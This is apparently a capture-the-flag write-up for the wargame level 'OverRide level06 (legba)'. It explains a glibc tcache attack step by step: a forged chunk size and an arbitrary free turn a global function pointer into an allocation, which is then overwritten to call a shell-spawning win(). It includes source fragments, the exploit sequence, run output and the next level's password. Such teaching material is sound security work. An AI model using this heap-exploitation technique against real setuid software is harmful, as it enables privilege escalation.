# OverRide - level06 (legba) Walkthrough

> 64-bit **arbitrary free → tcache → targeted allocation**. Forge a fake chunk size next to a
> global function pointer, free that pointer into tcache, malloc it back, and overwrite it with
> the planted `win()`.
> **Result (level07 password): `apon9g3l7g3cp9jaspawqd135ofcfu80`**

The earlier heap levels corrupted chunks you legitimately owned. level06 gives you a raw
**`free(any address)`** primitive and a way to **forge the size field**, which together turn the
allocator into an arbitrary-allocation machine.

---

## 0. Goal

`legba` is setuid `flag06`; `main()` runs `setreuid(geteuid(), geteuid())`, so a shell is `flag06`:

```
$ cat /home/flag06/.pass
apon9g3l7g3cp9jaspawqd135ofcfu80
```

And the program hands us *everything* up front:

```c
static void win(void) { system("/bin/sh"); }
...
printf("[LEGBA] veve @ %p\n", (void *)win);     // win()
printf("[LEGBA] gate @ %p\n", (void *)&g.path); // &g.path  (the pointer we must flip)
```

So there is no leaking to do — only the heap mechanics.

---

## 1. Recon

### 1-1. The target object

```c
static struct gate_s {
    char   _pad[8];        // +0
    size_t guard;          // +8    <- attacker-controlled (cmd_mark)
    void (*path)(void);    // +16   <- the function pointer we want to be win (cmd_cross)
    char   slack[32];      // +24
} g __attribute__((aligned(16)));
```

`cmd_cross()` simply calls `g.path()`. Flip `g.path` to `win` and cross.

### 1-2. The primitives

```c
cmd_mark()  : g.guard = rd_long();          // 8-byte write at &g+8
cmd_open()  : free((void *)rd_long());       // ★ ARBITRARY FREE
cmd_claim() : claimed = malloc(0x38); printf("claimed %p", claimed);
cmd_write() : read(fd, claimed, 0x38);       // write into the claimed chunk
```

There is **no command that writes `g.path` directly** — the only writes are to `g.guard` and to
`claimed`. So the plan must make `claimed` *point at* `g.path`.

### 1-3. Protections

`PIE / Canary / Full RELRO / NX / CET` — none relevant: no stack overflow, and the hijack is a
forward-edge call to `win` (which has `endbr64`, satisfying IBT).

---

## 2. How `free(anything)` becomes a win

`free(ptr)` treats `ptr` as a chunk's *user data*; the chunk header (and size) sits at `ptr - 0x10`
/ `ptr - 0x8`. glibc's `_int_free` validates, then (for a small size) drops the chunk into the
per-thread **tcache** — a LIFO freelist indexed by size. A later `malloc` of that size returns it.

The two checks we must satisfy for `free(&g.path)`:

1. **Alignment** — `&g.path` must be 16-aligned. `g` is `aligned(16)` and `path` is at `+16`, so
   `&g.path` is 16-aligned. ✓
2. **Size** — `free` reads the chunk size at `&g.path - 0x8`, which is exactly **`&g.guard`**.
   We pre-set it with `cmd_mark`!

```
    &g.path - 0x8  ==  &g.guard        (because path is at +16, guard at +8)
    so cmd_mark(0x40) plants a valid chunk size for free()
```

`0x40` is the chunk size that corresponds to `malloc(0x38)` (`tc_idx == 2`), so the freed pointer
lands in the very bin the next `malloc(0x38)` draws from.

### The sequence

```
mark(0x40)                 # g.guard = 0x40  -> fake size at &g.path-8
free(&g.path)              # &g.path enters tcache bin 2
claimed = malloc(0x38)     # tcache LIFO hands &g.path straight back  -> claimed == &g.path
write(p64(win))            # read() writes 8 bytes at &g.path  -> g.path = win
cross()                    # g.path() == win() -> system("/bin/sh")
```

Observed at runtime: `claimed == &g.path` (e.g. both `0x…c040`), confirming the allocator returned
our forged target.

---

## 3. Details that matter

- **Why `0x40`, not `0x41`.** `free` masks the flag bits, so `chunksize == 0x40` either way, but
  `malloc(0x38)`'s bin is derived from `0x40`. Planting `0x40` keeps it unambiguous. (`PREV_INUSE`
  is not required on the chunk being freed — tcache skips consolidation.)
- **tcache key / double-free.** On `free`, glibc writes a `key` at `&g.path + 8` (into `slack`) and
  checks it to catch double-frees. `slack` starts as zero (≠ the random key), so the single free is
  accepted.
- **Only 8 bytes written.** `cmd_write` calls `read(fd, claimed, 0x38)`, but `read` returns as soon
  as our 8 bytes arrive, so we overwrite just `g.path` and leave `slack` (and whatever follows `g`)
  intact — no collateral corruption before `cross`.
- **Scripting gotcha (as before).** After sending `5` for `cross`, `rd_long()`'s `read(fd, buf, 31)`
  can swallow `"5\n"` plus the start of the next line, truncating the shell command. A short
  `sleep` before feeding the shell fixes it.

---

## 4. Result

```
$ python3 exploit.py
[+] win()    = 0x58a6a64492c9
[+] &g.path  = 0x58a6a644c040
[+] claimed  = 0x58a6a644c040          # <- allocator returned our target
uid=1018(flag06) gid=1009(level06) groups=1009(level06),1001(levelgroup)
FLAG06:
apon9g3l7g3cp9jaspawqd135ofcfu80
```

**level07 password: `apon9g3l7g3cp9jaspawqd135ofcfu80`**  (verified: logs in as `level07`).

---

## 5. One-line summary (for review)

```
arbitrary free (cmd_open) + forgeable size field (cmd_mark writes g.guard == &g.path-8)
  └─ mark(0x40)        -> valid fake chunk header right below g.path
      └─ free(&g.path) -> &g.path inserted into tcache bin 2
          └─ malloc(0x38) -> returns &g.path (16-aligned, passes checks)
              └─ write(p64(win)) -> g.path = win
                  └─ cross() -> g.path() == win() -> system("/bin/sh")
                      └─ setreuid in main() => shell is flag06 => read /home/flag06/.pass
```

**Takeaways**
- An arbitrary `free` is an arbitrary *allocation* once you can forge the size field: tcache will
  hand the freed address right back to the next matching `malloc`.
- Structs that put a controllable integer (`guard`) 8 bytes below a function pointer (`path`)
  effectively place a *chunk size* exactly where `free` expects one.
- The tcache alignment check means your target must be 16-aligned — here guaranteed by
  `__attribute__((aligned(16)))` plus the `+16` field offset.
- As throughout OverRide, the printed `win`/`&g.path` make PIE, RELRO and CET irrelevant.
